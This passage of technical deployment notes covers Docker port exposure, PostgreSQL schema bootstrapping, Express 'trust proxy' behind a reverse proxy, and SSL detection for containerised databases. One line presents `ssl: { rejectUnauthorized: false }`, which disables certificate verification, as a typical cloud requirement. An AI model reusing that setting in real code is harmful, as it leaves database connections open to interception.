* **Rule of Thumb**: Only services that require host communication (like the API server receiving proxy traffic from Nginx) need `ports:`. Datastores (PostgreSQL, Redis) should never publish ports unless explicitly required for external DB administration.

---

## 28. Application-Level Schema Bootstrapping vs. Docker Init Scripts

### Limitations of `/docker-entrypoint-initdb.d`
* PostgreSQL's official Docker image executes `.sql` and `.sh` scripts placed inside `/docker-entrypoint-initdb.d/` **only when creating the data directory for the first time**.
* If the volume `postgres_data` already exists or if the database is running on a managed cloud service (Neon, Supabase, AWS RDS, GCP Cloud SQL), the entrypoint script is completely ignored.
* Mounting SQL files into Docker Compose binds deployment infrastructure tightly to host volume paths, increasing deployment fragility across environments.

### Idempotent Application-Level Bootstrapping
* By embedding `CREATE TABLE IF NOT EXISTS` and `CREATE INDEX IF NOT EXISTS` inside `db.initDb()`:
  - The application automatically bootstraps missing tables and indices upon startup before handling requests.
  - Existing tables and records remain completely untouched without errors.
  - The backend runs seamlessly across local Docker, automated test environments, bare-metal VPS, and external managed cloud databases without requiring manual SQL setup scripts.

---

## 29. Reverse Proxy Trust & Containerized Database SSL Detection

### Express `trust proxy` Behind Reverse Proxies (Nginx / Cloudflare)
* **The Problem**:
  - When an Express app runs behind a reverse proxy (like Nginx, AWS ALB, or Cloudflare), the direct TCP socket connection to Express originates from the reverse proxy server, not the end user.
  - The reverse proxy appends the original client's IP address to the `X-Forwarded-For` header.
  - By default, Express disables proxy trust (`app.get('trust proxy') === false`) to prevent IP spoofing attacks where an untrusted client sends arbitrary `X-Forwarded-For` headers.
  - However, when security libraries like `express-rate-limit` detect an `X-Forwarded-For` header while Express has `trust proxy: false`, they throw a `ValidationError` because relying on `req.ip` would either rate-limit the reverse proxy itself (collapsing all users into one quota) or reject the request.
* **The Solution**:
  - `app.set('trust proxy', 1);` informs Express that it is behind exactly 1 trusted reverse proxy layer (e.g. host Nginx).
  - Express will now take the rightmost IP in `X-Forwarded-For` as `req.ip`, ensuring accurate per-client rate limiting while remaining protected against spoofed header chains.

### PostgreSQL SSL Handshakes on Container Networks
* **The Problem**:
  - Cloud database providers (like Neon, Supabase, AWS RDS) typically require SSL encryption (`ssl: { rejectUnauthorized: false }`).
  - Common heuristic checks like `!url.includes('localhost') && !url.includes('127.0.0.1')` misclassify Docker service names (e.g., `postgresql://postgres:...@postgres:5432/...`) as cloud databases.
  - Because official PostgreSQL Docker images do not enable SSL out of the box, connecting with `ssl: true` causes PostgreSQL to immediately terminate the connection with `Error: The server does not support SSL connections`.
* **The Solution**:
  - Distinguish internal Docker network aliases (`@postgres:`) alongside loopback addresses (`localhost`, `127.0.0.1`).
  - Allow explicit override via environment variable (`DB_SSL=true`) or query parameter (`sslmode=require`).
  - Default internal hosts to non-SSL while keeping cloud connections encrypted.

